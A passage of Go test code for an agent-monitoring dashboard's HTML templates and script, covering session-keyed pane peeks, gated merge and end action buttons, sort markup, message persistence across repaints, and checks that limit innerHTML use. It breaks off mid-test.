	live := dashboardData{
		PeekEnabled: true,
		Agents: []Agent{{
			SessionID: "s1", SourceApp: "app", Status: statusWaiting,
			TmuxSession: "sess", TmuxPane: "%3", LiveTmux: true,
		}},
	}
	if got := render(live); !strings.Contains(got, `aria-label="show pane for sess"`) {
		t.Errorf("peek button must carry an aria-label naming its session:\n%s", got)
	}

	// Peek on but the row has no live pane: no peek button, no merge toggle, so the
	// controls cell shows "—" rather than an empty .ctrlwrap.
	dead := dashboardData{
		PeekEnabled: true,
		Agents: []Agent{{
			SessionID: "s1", SourceApp: "app", Status: statusWaiting, LiveTmux: false,
		}},
	}
	got := render(dead)
	if strings.Contains(got, `class="peek"`) {
		t.Errorf("no live pane: peek button must not render:\n%s", got)
	}
	if !strings.Contains(got, `<div class="ctrlwrap">—</div>`) {
		t.Errorf("no live pane: controls cell must fall back to \"—\":\n%s", got)
	}
}

// The merge-queue table gains an actions column under peek OR merge (#199): every
// row must render as many cells as the header, the peek panerow (spanning them
// all) only for a live pane with peek on, and a row with neither control "—".
// mqRowRe splits the queue table into rows; a row carries an id only when it has a session (the block chip's jump target).
var mqRowRe = regexp.MustCompile(`<tr(?: id="[^"]*")?>`)

func TestContentTemplate_QueueActionsColumn(t *testing.T) {
	tdRe, dashRe := regexp.MustCompile(`<td[\s>]`), regexp.MustCompile(`class="ctrlwrap">\s*—\s*</div>`)
	queued := []Agent{
		{SessionID: "live", Branch: "a", TmuxPane: "%3", LiveTmux: true},
		{SessionID: "dead", Branch: "b"},
		{Branch: "c"}, // no session id, so no end button either
	}
	for _, tc := range []struct {
		name       string
		peek, exec bool
	}{
		{"peek only", true, false},
		{"exec only", false, true},
		{"both", true, true},
	} {
		t.Run(tc.name, func(t *testing.T) {
			var buf bytes.Buffer
			d := dashboardData{PeekEnabled: tc.peek, ExecEnabled: tc.exec, QueuedAgents: queued}
			if err := dashboardTmpl.ExecuteTemplate(&buf, "content", d); err != nil {
				t.Fatal(err)
			}
			_, table, _ := strings.Cut(buf.String(), `<table class="mq"`)
			table, _, _ = strings.Cut(table, "</table>")
			head, body, _ := strings.Cut(table, "</thead>")
			ths := strings.Count(head, "<th>") + strings.Count(head, "<th ")
			rows := mqRowRe.Split(body, -1)[1:]
			if len(rows) != len(queued) {
				t.Fatalf("inspected %d rows, want %d:\n%s", len(rows), len(queued), body)
			}
			for i, row := range rows {
				row, _, _ = strings.Cut(row, `<tr class="panerow"`)
				if tds := len(tdRe.FindAllString(row, -1)); tds != ths {
					t.Errorf("row %d renders %d cells under %d headers:\n%s", i, tds, ths, row)
				}
				// Only the last row has neither a live pane nor a session id; the dead one has end under exec.
				wantDash := i == 2 || (i == 1 && !tc.exec)
				if got := dashRe.MatchString(row); got != wantDash {
					t.Errorf("row %d shows \"—\" = %v, want %v:\n%s", i, got, wantDash, row)
				}
			}
			panerow := fmt.Sprintf(`data-peek-row="live"><td colspan="%d">`, ths)
			if got := strings.Contains(body, panerow); got != tc.peek {
				t.Errorf("live-pane panerow spanning %d rendered = %v, want %v:\n%s", ths, got, tc.peek, body)
			}
			if n := strings.Count(body, `class="panerow"`); n > 1 {
				t.Errorf("only the live-pane row may get a panerow, got %d:\n%s", n, body)
			}
		})
	}
}

// renderDashboard executes the full dashboardTmpl (mirroring handleDashboard,
// server.go:532) rather than just the "content" sub-template, since the
// data-csrf attribute lives on <body>, outside "content".
func renderDashboard(t *testing.T, d dashboardData) string {
	t.Helper()
	d.Now = time.Now()
	var buf bytes.Buffer
	if err := dashboardTmpl.Execute(&buf, d); err != nil {
		t.Fatal(err)
	}
	return buf.String()
}

// The footer surfaces the running build so an open board makes it obvious
// whether serve was restarted after a rebuild (issue #118): the short version
// is visible inline, and the full versionString() (commit + build date) rides
// in the title tooltip, reusing the single source of truth in main.go.
func TestDashboardRendersVersionInFooter(t *testing.T) {
	d := dashboardData{
		Version:       "1.2.3",
		VersionDetail: "clodhopper 1.2.3 (commit abc1234, built 2026-01-01T00:00:00Z)",
	}
	html := renderDashboard(t, d)
	if !strings.Contains(html, `<span class="ck-ver" title="clodhopper 1.2.3 (commit abc1234, built 2026-01-01T00:00:00Z)">1.2.3</span>`) {
		t.Fatalf("footer missing version span with detail tooltip; got:\n%s", html)
	}
}

// A session waiting on subagents renders a background badge with the count
// (singular/plural) and a ticking running time, the separator hidden from AT.
func TestDashboardRendersWaitingOnSubagents(t *testing.T) {
	for _, c := range []struct {
		n, shells int
		text      string
	}{{1, 0, "waiting on 1 agent"}, {2, 0, "waiting on 2 agents"}, {0, 1, "waiting on 1 shell"}, {0, 2, "waiting on 2 shells"}, {1, 1, `waiting on 2 tasks<span class="ck-sr"> (1 agent, 1 shell)</span>`}} {
		d := dashboardData{Agents: []Agent{{SessionID: "s1", Status: statusSubagents, Subagents: c.n, Shells: c.shells, WaitingOn: waitingOn(c.n, c.shells), SubagentSince: 1700000000, SubagentAge: "6m"}}}
		if c.n > 0 && c.shells > 0 {
			d.Agents[0].WaitingOnDetail = "1 agent, 1 shell"
		}
		html := renderDashboard(t, d)
		// The trailing space keeps "waiting on 1 agent" from matching the plural.
		for _, want := range []string{c.text + " ", `class="status background"`, `<span aria-hidden="true">·</span>`, `<span class="ck-sr">running </span>`, `<span data-since="1700000000">6m</span>`} {
			if !strings.Contains(html, want) {
				t.Errorf("%d subagents: %q missing in:\n%s", c.n, want, html)
			}
		}
	}
	// The mixed "tasks" count is also broken down on hover (screen readers get it above).
	d := dashboardData{Agents: []Agent{{SessionID: "s1", Status: statusSubagents, Subagents: 1, Shells: 1, WaitingOn: "2 tasks", WaitingOnDetail: "1 agent, 1 shell"}}}
	html := renderDashboard(t, d)
	if want := `<span class="ck-badge" title="1 agent, 1 shell">`; !strings.Contains(html, want) {
		t.Errorf("mixed breakdown: %q missing", want)
	}
	// A plain count carries neither.
	d.Agents[0] = Agent{SessionID: "s1", Status: statusSubagents, Subagents: 2, WaitingOn: "2 agents"}
	if html := renderDashboard(t, d); strings.Contains(html, `<span class="ck-badge" title=`) {
		t.Error("plain count should carry no breakdown title")
	}
}

// PR-action buttons (squash/admin/close/ready) render in the roster only when
// --enable-merge is on, and the CSRF token is only echoed onto <body> in that
// case too — the JS action handler reads it from data-csrf.
func TestDashboardRendersActionButtonsOnlyWhenEnabled(t *testing.T) {
	base := dashboardData{Agents: []Agent{{SessionID: "s1", Branch: "feature", Status: statusWaiting}}}
	// disabled
	off := base
	off.ExecEnabled = false
	// Quoted: the template always quotes the attribute, while the page's CSS
	// targets end with the unquoted [data-action=end].
	if strings.Contains(renderDashboard(t, off), `data-action="`) {
		t.Fatal("action buttons rendered while disabled")
	}
	// enabled
	on := base
	on.ExecEnabled = true
	on.CSRFToken = "tok"
	html := renderDashboard(t, on)
	if !strings.Contains(html, "data-action=") || !strings.Contains(html, `data-csrf="tok"`) {
		t.Fatal("action buttons / csrf token missing while enabled")
	}
}

func TestDashboardRendersForceToggleWhenEnabled(t *testing.T) {
	base := dashboardData{Agents: []Agent{{SessionID: "s1", Branch: "feature", Status: statusWaiting}}}
	off := base // ExecEnabled false
	if strings.Contains(renderDashboard(t, off), "practforce") {
		t.Fatal("force toggle rendered while merge disabled")
	}
	on := base
	on.ExecEnabled = true
	on.CSRFToken = "tok"
	if !strings.Contains(renderDashboard(t, on), "practforce") {
		t.Fatal("force toggle missing while merge enabled")
	}
}

// The reload-plugins report gets a clear control (#138), part of the opt-in
// .ck-bulk block; it starts hidden since there is no report until a run.
func TestDashboardRendersReloadClearOnlyWhenEnabled(t *testing.T) {
	const want = `aria-controls="ck-reloadout" hidden>clear report</button>`
	if strings.Contains(renderDashboard(t, dashboardData{}), `id="ck-reloadclear"`) {
		t.Fatal("clear report button rendered while merge disabled")
	}
	if !strings.Contains(renderDashboard(t, dashboardData{ExecEnabled: true, CSRFToken: "tok"}), want) {
		t.Fatalf("clear report button missing or not hidden/aria-controlled while merge enabled; want %q", want)
	}
}

// restart (all) is part of the same opt-in .ck-bulk surface as reload (#145),
// with its own hidden clear control, and sits in an .actgroup as a .pract so the
// roster's two-step arm/confirm guards it: /exit kills every target's process.
func TestDashboardRendersRestartOnlyWhenEnabled(t *testing.T) {
	if strings.Contains(renderDashboard(t, dashboardData{}), `id="ck-restartall"`) {
		t.Fatal("restart (all) rendered while merge disabled")
	}
	html := renderDashboard(t, dashboardData{ExecEnabled: true, CSRFToken: "tok"})
	for _, want := range []string{
		`<span class="actgroup">`,
		`id="ck-restartall" class="ck-btn pract" data-action="broadcast-restart"`,
		`aria-controls="ck-restartout" hidden>clear report</button>`,
	} {
		if !strings.Contains(html, want) {
			t.Errorf("restart (all) markup missing %q while merge enabled", want)
		}
	}
}

// sessionGroup returns the roster row's session action group, from its opening
// tag up to the PR group that follows it.
func sessionGroup(t *testing.T, html, sid string) string {
	t.Helper()
	start := strings.Index(html, `class="actgroup actsession" data-session="`+sid+`"`)
	end := strings.Index(html, `class="actgroup prform" data-session="`+sid+`"`)
	if start < 0 || end < start {
		t.Fatalf("no session group before the PR group for %s", sid)
	}
	return html[start:end]
}

// The per-row End button (dismiss this roster row) is part of the opt-in write
// surface, so it must be absent unless --enable-merge is on — and, unlike the
// tmux session actions, it must render even for a row with no live pane, since
// those stale rows are what End exists to clear.
func TestDashboardRendersEndButtonOnlyWhenEnabled(t *testing.T) {
	base := dashboardData{Agents: []Agent{{SessionID: "s1", Branch: "feature", Status: statusWaiting}}}
	off := base // ExecEnabled false
	if strings.Contains(renderDashboard(t, off), `data-action="end"`) {
		t.Fatal("End button rendered while merge disabled")
	}
	on := base
	on.ExecEnabled = true
	on.CSRFToken = "tok"
	html := renderDashboard(t, on)
	if !strings.Contains(html, `data-action="end"`) {
		t.Fatal("End button missing while merge enabled")
	}
	// Not gated on HasPane: this agent has none.
	if on.Agents[0].HasPane {
		t.Fatal("fixture unexpectedly has a pane")
	}
	// It sits in the session group, which renders even without a pane; the old
	// right-hand row cluster is gone.
	sess := sessionGroup(t, html, "s1")
	if !strings.Contains(sess, `data-action="end"`) {
		t.Fatal("End button must sit in the session group of a pane-less row")
	}
	if strings.Contains(sess, `data-action="monitor-ci"`) {
		t.Fatal("pane-gated session actions rendered for a row with no pane")
	}
	if strings.Contains(html, "rowcol") || strings.Contains(html, `class="actgroup rowform"`) {
		t.Fatal("the roster still renders the old row-actions cluster")
	}
	withPane := on
	withPane.Agents = []Agent{{SessionID: "s1", Branch: "feature", Status: statusWaiting, HasPane: true}}
	if !strings.Contains(sessionGroup(t, renderDashboard(t, withPane), "s1"), `data-action="end"`) {
		t.Fatal("End button must sit in the session group of a row with a pane")
	}
	// End keeps the two-step arm/confirm flow.
	if strings.Contains(html, `data-action="end" data-noconfirm`) {
		t.Fatal("End must not opt out of the confirm step")
	}
}

// The End action reuses the PR cluster's already-proven JS, but contributes two
// new string literals to it: its own CAVEAT entry (the confirm-step warning) and
// its membership in the "clears" set (which keeps the row locked so the poller
// can drop it). A typo in either is silent at runtime, so assert both are wired
// into the rendered dashboard whenever the write surface is on.
func TestDashboardWiresEndIntoActionScript(t *testing.T) {
	on := dashboardData{
		Agents:      []Agent{{SessionID: "s1", Branch: "feature", Status: statusWaiting}},
		ExecEnabled: true,
		CSRFToken:   "tok",
	}
	html := renderDashboard(t, on)
	if !strings.Contains(html, "end: 'dismiss this row from the dashboard") {
		t.Error("CAVEAT has no entry for the end action")
	}
	// Anchor on the clears declaration itself, not on a bare "action === 'end'"
	// substring: that also appears in other branches of the action handler, so a
	// loose match still passes when end is dropped from the clears set — the very
	// regression this guards.
	if !strings.Contains(html, "var clears = (action === 'end' || action === 'dismiss');") {
		t.Error("end is not included in the row-clearing (clears) set")
	}
}

// Sorting the pinned roster by status (issue #142) orders by urgency, and the
// urgency ranking is the server's: the status cell carries StatusRank so the JS
// compares that number and never keeps a second ranking table of its own. The
// sortable headers ship as plain text — the sort affordance is JS-added only
// while pinned, so an unpinned board never looks sortable.
func TestDashboardRosterSortMarkup(t *testing.T) {
	html := renderDashboard(t, dashboardData{
		Agents: []Agent{{SessionID: "s1", SourceApp: "app1", Status: statusIdle, StatusRank: 5, IdleSince: 42}},
	})
	for _, want := range []string{
		`<td data-label="status" data-rank="5" class="status idle">`,
		`<td class="idle" data-label="idle" data-since="42">`,
		`<th data-sort="app">app</th><th data-sort="status">status</th><th>doing</th><th data-sort="idle">idle</th>`,
	} {
		if !strings.Contains(html, want) {
			t.Errorf("roster sort markup missing: %s", want)
		}
	}
	if strings.Contains(html, `<th aria-sort`) || strings.Contains(html, `<button type="button" class="sortbtn"`) {
		t.Error("server markup must not render a sort affordance; JS adds it only while pinned")
	}
}

// The column sort runs inside the pin apply(), which swapContent already calls
// after every #content swap, and must land before `order` is rebuilt so the
// sorted order is what stays frozen across polls.
func TestDashboardPinSortWiring(t *testing.T) {
	db, _ := openDB(filepath.Join(t.TempDir(), "events.db"))
	defer db.Close()
	body := getBody(t, db, "/")
	// Source position stands in for execution order: that stretch of apply() is straight-line code.
	iSort, iOrder := strings.Index(body, `desired.sort(function (x, y) {`), strings.Index(body, `      order = desired;`)
	if iSort < 0 || iOrder < 0 || iSort > iOrder {
		t.Errorf("sort must run before the frozen order is rebuilt: sort=%d order=%d", iSort, iOrder)
	}
}

// e2e/tests/swap.spec.ts checks the session-keyed peek refocus in Chromium,
// which has CSS.escape, so it cannot see this: the refocus matches by scanning
// rather than by an interpolated selector (CSS.escape is absent on older engines).
func TestDashboardPeekRefocusScansRatherThanBuildingASelector(t *testing.T) {
	db, _ := openDB(filepath.Join(t.TempDir(), "events.db"))
	defer db.Close()
	body := getBody(t, db, "/")
	if gone := `'#content .panerow[data-peek-row="'`; strings.Contains(body, gone) {
		t.Errorf("peek refocus must match data-peek-row by scanning, not: %s", gone)
	}
}

// The pin apply() runs only from swapContent, after #content was replaced
// wholesale, so the pre-swap focused node is already detached by then and a
// focus restore inside apply() can never fire; swapContent refocuses the
// capsule itself. Keep that dead idiom from creeping back.
func TestDashboardPinApplyHasNoDeadFocusRestore(t *testing.T) {
	db, _ := openDB(filepath.Join(t.TempDir(), "events.db"))
	defer db.Close()
	body := getBody(t, db, "/")
	for _, gone := range []string{
		`var pfocus = document.activeElement;`,
		`pfocus.closest('#content .panecap')`,
		`pfocus.focus({ preventScroll: true })`,
	} {
		if strings.Contains(body, gone) {
			t.Errorf("pin apply() runs after the innerHTML swap, so this focus restore can never fire: %s", gone)
		}
	}
}

// The capsule renders with its class, tab stop and static name.
func TestDashboardPeekCapsuleMarkup(t *testing.T) {
	d := dashboardData{
		PeekEnabled: true,
		Agents: []Agent{{
			SessionID: "s1", SourceApp: "app", Status: statusWaiting,
			TmuxSession: "sess", TmuxPane: "%3", LiveTmux: true,
		}},
	}
	body := renderDashboard(t, d)
	if !strings.Contains(body, `<pre class="panecap" tabindex="0" aria-label="pane capture"></pre>`) {
		t.Error(`the capsule must render as <pre class="panecap" tabindex="0" aria-label="pane capture"></pre>`)
	}
}

// The dashboard carries no live-region machinery at all (#108): its sole user
// runs no assistive tech, and live regions were implicated in tab memory growth
// (#119). Render every optional surface and make sure none comes back, in
// markup or in script.
func TestDashboardHasNoLiveRegions(t *testing.T) {
	body := renderDashboard(t, dashboardData{
		PeekEnabled: true,
		ExecEnabled: true,
		CSRFToken:   "tok",
		Agents: []Agent{{
			SessionID: "s1", SourceApp: "app", Branch: "feature", Status: statusWaiting,
			TmuxSession: "sess", TmuxPane: "%3", LiveTmux: true,
		}},
	})
	for _, bad := range []string{"aria-live", "aria-atomic", `role="status"`} {
		if strings.Contains(body, bad) {
			t.Errorf("dashboard still contains %s", bad)
		}
	}
}

// The pane peek must identify a roster row by its SESSION id, not by the tmux
// pane id. Two sessions can be attached to one tmux pane, so a pane id addresses
// more than one row: keyed that way, the poller's carry-over re-opened the peek
// on whichever row rendered first and collapsed the row the reader was in, and
// the aria-expanded scan lit the wrong button. Every lookup keys on data-peek /
// data-peek-row (the session id, unique per roster row because agentRoster groups
// by a non-empty session_id); the pane id survives only as the fetch payload on
// the button.
func TestHandleDashboard_PeekKeysOnSessionNotPane(t *testing.T) {
	db, _ := openDB(filepath.Join(t.TempDir(), "events.db"))
	defer db.Close()
	body := getBody(t, db, "/")

	for _, frag := range []string{
		// swapContent carry-over: capture and match on the session id.
		`sess: rows[i].getAttribute('data-peek-row'),`,
		`if (newRows[r].getAttribute('data-peek-row') !== op.sess) continue;`,
		`if (btns[b].getAttribute('data-peek') === op.sess) {`,
		// Row/button lookup and the toggle + Esc paths.
		`if (rows[i].getAttribute('data-peek-row') === sess) return rows[i];`,
		`if (btns[i].getAttribute('data-peek') === sess) return btns[i];`,
		`if (n.classList.contains('panerow')) closePane(n.getAttribute('data-peek-row'), false);`,
		`var psess = peekBtn.getAttribute('data-peek');`,
		`var psess = scope.getAttribute('data-peek-row') || scope.getAttribute('data-peek');`,
		`if (!rows[i].hidden && closePane(rows[i].getAttribute('data-peek-row'), false)) closed = true;`,
		// The pane id is still what /api/pane is asked for, read off the button.
		`var pane = btn ? btn.getAttribute('data-pane') : '';`,
		`fetch('/api/pane?pane=' + encodeURIComponent(pane)`,
	} {
		if !strings.Contains(body, frag) {
			t.Errorf("peek must key on the session id — fragment missing: %s", frag)
		}
	}

	// The peek key is an unvalidated session id, so it must never be interpolated
	// into a CSS selector — not even behind the CSS.escape fallback.
	if strings.Contains(body, `'.panerow[data-peek-row="'`) {
		t.Error("peek row lookup must not build a selector from the session id")
	}

	// Opening either panel must collapse the other one on the same roster row,
	// in BOTH directions, and the peek half of that must still be session-keyed.
	for _, frag := range []string{
		// actions opening closes an open peek …
		`if (n.classList.contains('panerow')) closePane(n.getAttribute('data-peek-row'), false);`,
		// The third argument keeps remembered action messages: this collapse is a
		// panel switch, not a dismissal (see TestDashboardPeekSwitchKeepsRememberedMessages).
		`else closeAct(n.getAttribute('data-actions-row'), false, true);`,
		// … and both openers route through the shared collapse.
		"function openPane(sess) {\n      var row = paneRow(sess);",
	} {
		if !strings.Contains(body, frag) {
			t.Errorf("peek/actions must close each other — fragment missing: %s", frag)
		}
	}
	// Both openers must reach closeOtherPanels, each checked over a window after
	// its own definition rather than as one long literal: the exact guard lines
	// in between are free to be reflowed, the call is not.
	for _, fn := range []string{"function openPane(sess) {", "function openAct(sess) {"} {
		i := strings.Index(body, fn)
		if i < 0 || !strings.Contains(body[i:min(i+400, len(body))], "closeOtherPanels(row);") {
			t.Errorf("%s must call closeOtherPanels so the sibling panel collapses", fn)
		}
	}

	// No lookup may key a row's identity on the pane id any more.
	for _, gone := range []string{
		`data-pane-row`,
		`getAttribute('data-pane') === op.pane`,
	} {
		if strings.Contains(body, gone) {
			t.Errorf("pane-keyed row identity still present in the page: %s", gone)
		}
	}
}

// The rendered roster row must carry the session identity on BOTH halves of the
// peek (the ⤢ button and its panerow) while the button keeps the pane id for the
// capture fetch, and two rows sharing one tmux pane must still render distinct
// peek keys — the whole point of re-keying off the pane id.
func TestContentTemplate_PeekIdentityIsSessionAcrossSharedPane(t *testing.T) {
	d := dashboardData{
		PeekEnabled: true,
		Agents: []Agent{
			{SessionID: "sess-a", SourceApp: "app", Status: statusWaiting,
				TmuxSession: "sess", TmuxPane: "%7", LiveTmux: true},
			{SessionID: "sess-b", SourceApp: "app", Status: statusWaiting,
				TmuxSession: "sess", TmuxPane: "%7", LiveTmux: true},
		},
	}
	var buf bytes.Buffer
	if err := dashboardTmpl.ExecuteTemplate(&buf, "content", d); err != nil {
		t.Fatal(err)
	}
	html := buf.String()

	for _, sess := range []string{"sess-a", "sess-b"} {
		// One combined fragment, not three independent ones: each attribute has to
		// sit on THIS session's button, not merely somewhere on the page. Checked
		// separately, two buttons with their aria-controls swapped would pass —
		// and pointing a toggle at another row's panel is the very bug class this
		// whole fix is about. Now that the key is unique, the toggle can name its
		// panel the way the sibling actions toggle does: aria-controls matching
		// the row's id.
		if !strings.Contains(html, `class="peek" data-pane="%7" data-peek="`+sess+`" aria-expanded="false" aria-controls="panerow-`+sess+`"`) {
			t.Errorf("peek button for %s must carry data-pane, data-peek and its own aria-controls:\n%s", sess, html)
		}
		if !strings.Contains(html, `<tr class="panerow" hidden id="panerow-`+sess+`" data-peek-row="`+sess+`">`) {
			t.Errorf("panerow for %s must be keyed by session id:\n%s", sess, html)
		}
	}
	// Two rows, one pane, two distinct identities — nothing keyed on the pane.
	if n := strings.Count(html, `data-peek-row=`); n != 2 {
		t.Errorf("expected 2 keyed panerows, got %d:\n%s", n, html)
	}
	if strings.Contains(html, "data-pane-row") {
		t.Errorf("panerow must no longer be keyed on the tmux pane id:\n%s", html)
	}
}

// A failed PR-action result used to survive only until the next poll repainted
// #content with a fresh, empty .actmsg — anywhere from ~0s to the whole refresh
// interval (issue #98). swapContent now re-applies remembered failure text. The
// restore is order-INdependent (the carry-over's hidden attribute does not hide
// groups from querySelectorAll, and the pin reorder re-appends existing nodes
// rather than re-rendering them), so what is pinned here is placement, not an
// invariant: the guarded call must stay inside swapContent's repaint fix-ups,
// adjacent to the pin-apply call.
func TestDashboardActionMessageSurvivesContentSwap(t *testing.T) {
	on := dashboardData{
		Agents:      []Agent{{SessionID: "s1", Branch: "feature", Status: statusWaiting}},
		ExecEnabled: true,
		CSRFToken:   "tok",
	}
	html := renderDashboard(t, on)

	// One contiguous fragment (html/template strips JS comments, so these are the
	// two adjacent statements as shipped): the restore runs guarded, and it sits
	// with the other repaint fix-up rather than drifting elsewhere in the file.
	call := `      try { if (window.__ckActMsgs) window.__ckActMsgs.restore(); } catch (e) {}
      try { if (window.__ckPin && window.__ckPin.isOn()) window.__ckPin.apply(); } catch (e) {}`
	if !strings.Contains(html, call) {
		t.Errorf("action-message restore no longer runs (guarded) immediately before the pin reorder:\n%s", call)
	}

	// The holder itself, and the 5s floor the fix exists to guarantee.
	if !strings.Contains(html, "var ACTMSG_MIN_MS = 5000;") {
		t.Error("the 5000ms minimum-visibility constant is not shipped")
	}
	if !strings.Contains(html, "window.__ckActMsgs = { note: noteMsg, clear: clearMsgNote, restore: restoreMsgs };") {
		t.Error("__ckActMsgs holder not exported from the merge IIFE")
	}
}

// Only results the reader must not miss are remembered: the failure, timeout and
// network-error branches, and a merge/close's "started in tmux window" notice
// (#188: the merge runs on out of sight, so the pointer to it must outlive the
// next poll). Any other success either clears its row or needs no second look,
// and remembering it would re-paint stale text over a live row. Equally,
// a superseded message ('working…' on a retry) must drop its note so a stale
// failure cannot resurrect.
func TestDashboardActionMessagePersistsOnlyFailuresAndMerges(t *testing.T) {
	on := dashboardData{
		Agents:      []Agent{{SessionID: "s1", Branch: "feature", Status: statusWaiting}},
		ExecEnabled: true,
		CSRFToken:   "tok",
	}
	html := renderDashboard(t, on)

	// Failure, timeout and a started merge share one note() call, placed after
	// both writes.
	fail := `            if (d.timedOut) msg.textContent = 'timed out — verify before retrying';
            if (!d.ok || d.timedOut || merges) noteMsg(group, msg.textContent);`
	if !strings.Contains(html, fail) {
		t.Errorf("failure/timeout/merge-started results are no longer remembered across repaints:\n%s", fail)
	}
	// The rejected-fetch branch.
	catchFrag := `          if (msg) { msg.textContent = 'request failed: ' + e; noteMsg(group, msg.textContent); }`
	if !strings.Contains(html, catchFrag) {
		t.Errorf("a rejected /api/action fetch no longer remembers its message:\n%s", catchFrag)
	}
	// Firing again supersedes whatever was there.
	if !strings.Contains(html, `      if (msg) { clearMsgNote(group); msg.textContent = 'working…'; }`) {
		t.Error("firing an action no longer drops the previously remembered message")
	}
	// The success text is written in the same expression as the failure text, so a
	// literal negative ("no note() next to 'done'") could never fail. Count the
	// call sites instead: exactly two may exist — the guarded failure/timeout/merge
	// one asserted above and the .catch one — so ANY new noteMsg call, including
	// one added to the ok branch, trips this.
	// 3 = the one declaration plus exactly those two call sites.
	const wantNoteMentions = 3
	if got := strings.Count(html, "noteMsg("); got != wantNoteMentions {
		t.Errorf("noteMsg( appears %d time(s), want %d (its declaration, the failure/timeout/merge guard and the .catch branch); a new call site — e.g. on the success branch — must not remember its result across repaints", got, wantNoteMentions)
	}
	// Keyed by group class as well as session: several .actgroups share a session.
	if !strings.Contains(html, "var ACTMSG_GROUPS = ['actsession', 'prform', 'rowform', 'blockform', 'unblockform'];") {
		t.Error("remembered messages are no longer keyed by group class")
	}
}

// Collapsing a row's actions panel is a deliberate dismissal of whatever result
// it was showing. unlock(group, false) leaves the remembered failure text in
// place on purpose (the reader may not have read it yet), so without an explicit
// clear here a repaint inside the 5s window would re-paint the dismissed text.
func TestDashboardClosingActionsPanelClearsRememberedMessages(t *testing.T) {
	on := dashboardData{
		Agents:      []Agent{{SessionID: "s1", Branch: "feature", Status: statusWaiting}},
		ExecEnabled: true,
		CSRFToken:   "tok",
	}
	html := renderDashboard(t, on)

	// Contiguous through row.hidden, so the clear is pinned to the close path
	// itself (html/template blanks the comment lines above it). The !keepMsgs
	// guard is part of the fragment: the clear must stay opt-out, not
	// unconditional (see the peek-switch test below).
	frag := `      if (!keepMsgs && window.__ckActMsgs) {
        var gs = row.querySelectorAll('.actgroup');
        for (var i = 0; i < gs.length; i++) window.__ckActMsgs.clear(gs[i]);
      }
      row.hidden = true;`
	if !strings.Contains(html, frag) {
		t.Errorf("collapsing the actions panel no longer drops that row's remembered messages, so a dismissed failure can be re-painted:\n%s", frag)
	}
}

// The peek-switch path is NOT a dismissal. closeOtherPanels fires when the user
// opens the sibling peek on the same row to investigate a failure they just saw;
// clearing the note there would delete the message from actMsgs so restoreMsgs
// has nothing to restore, and re-opening the actions panel after the next repaint
// would show a blank .actmsg — the very bug this work exists to fix.
func TestDashboardPeekSwitchKeepsRememberedMessages(t *testing.T) {
	on := dashboardData{
		Agents:      []Agent{{SessionID: "s1", Branch: "feature", Status: statusWaiting}},
		ExecEnabled: true,
		CSRFToken:   "tok",
	}
	html := renderDashboard(t, on)

	// Only closeOtherPanels may pass keepMsgs.
	keep := `          else closeAct(n.getAttribute('data-actions-row'), false, true);`
	if !strings.Contains(html, keep) {
		t.Errorf("closeOtherPanels must close the actions panel WITHOUT clearing its notes — the user is switching to peek, not dismissing:\n%s", keep)
	}
	// The deliberate-dismissal call sites must NOT pass it, or every close would
	// keep the notes and the dismissal fix above would be undone.
	dismiss := []string{
		`if (actBtn.getAttribute('aria-expanded') === 'true') { closeAct(sess, false); return; }`,
		`if (sess) closed = closeAct(sess, true);`,
		`if (!arows[k].hidden && closeAct(arows[k].getAttribute('data-actions-row'), false)) closed = true;`,
	}
	for _, frag := range dismiss {
		if !strings.Contains(html, frag) {
			t.Errorf("this deliberate-dismissal closeAct call site must clear notes (no keepMsgs argument):\n%s", frag)
		}
	}
	// Disarming stays unconditional: an armed destructive confirm must never
	// survive out of sight, whatever the reason the panel is closing.
	disarm := `      if (window.__ckDisarm) window.__ckDisarm(row);`
	if !strings.Contains(html, disarm) {
		t.Errorf("closeAct must disarm on every path, including the peek switch:\n%s", disarm)
	}
	// The literals above enumerate the call sites we know about; they stay green
	// if a NEW call site appears and forgets to decide keepMsgs. Pin the total so
	// adding one forces a conscious choice here. 5 = the declaration plus the four
	// calls (one keep, three dismiss).
	const wantCloseAct = 5
	if got := strings.Count(html, "closeAct("); got != wantCloseAct {
		t.Errorf("dashboard renders %d closeAct( occurrences, want %d: a new call site must decide whether it is a dismissal (clear notes) or an incidental panel swap (keepMsgs), and be enumerated above", got, wantCloseAct)
	}
}

// Structural backstop for the exact-literal assertions elsewhere: the restore
// path re-applies raw git/gh subprocess output, which scrubString strips secrets
// from but does not HTML-escape. It must never re-enter the HTML parser, so no
// innerHTML assignment may appear anywhere in restoreMsgs.
func TestDashboardActionMessageRestoreNeverUsesInnerHTML(t *testing.T) {
	on := dashboardData{
		Agents:      []Agent{{SessionID: "s1", Branch: "feature", Status: statusWaiting}},
		ExecEnabled: true,
		CSRFToken:   "tok",
	}
	html := renderDashboard(t, on)

	start := strings.Index(html, "function restoreMsgs() {")
	if start < 0 {
		t.Fatal("restoreMsgs not found; the innerHTML invariant below is meaningless")
	}
	rest := html[start:]
	// Assumes restoreMsgs is indented four spaces, so its closing brace is the
	// first "\n    }" after the opening line. If the file's indentation changes,
	// update this delimiter — otherwise the slice truncates early and the check
	// silently passes on a shortened body.
	end := strings.Index(rest, "\n    }")
	if end < 0 {
		t.Fatal("could not find the end of restoreMsgs; the innerHTML invariant below is meaningless")
	}
	body := rest[:end]
	if regexp.MustCompile(`(?i)innerHTML|insertAdjacentHTML|outerHTML`).MatchString(body) {
		t.Errorf("restoreMsgs must assign remembered text with textContent only — it re-applies raw subprocess output, which must never re-enter the HTML parser:\n%s", body)
	}
}

// wantInnerHTML is the number of innerHTML occurrences the dashboard template is
// allowed to render: exactly two, both in swapContent and both painting the SAME
// server-rendered, html/template-escaped markup (never subprocess output):
//  1. `tpl.innerHTML = html` — the primary path, materialising the markup into an
//     inert, disconnected <template> fragment before it is swapped into #content
//     (#119 moved this off the live node).
//  2. `content.innerHTML = html` — a legacy last resort for engines with no real
//     <template> support (IE11 / Safari <=7), reproducing the exact pre-#119
//     in-place paint so that tail is not left broken.
//
// Both take the identical, already-escaped server string, so the sink count rose
// without widening what can reach the parser. Complements the restoreMsgs slice
// above, which a helper indirection (paintMsg(el, t) { el.innerHTML = t; }) could
// route around.
const wantInnerHTML = 2

// The dashboard paints raw git/gh subprocess output, so any NEW innerHTML in this
// template needs a deliberate security look before the count is bumped.
func TestDashboardInnerHTMLOccurrencesAreAccountedFor(t *testing.T) {
	on := dashboardData{
		Agents:      []Agent{{SessionID: "s1", Branch: "feature", Status: statusWaiting}},
		ExecEnabled: true,
		CSRFToken:   "tok",
	}
	html := renderDashboard(t, on)

	got := len(regexp.MustCompile(`(?i)innerHTML`).FindAllString(html, -1))
	if got != wantInnerHTML {
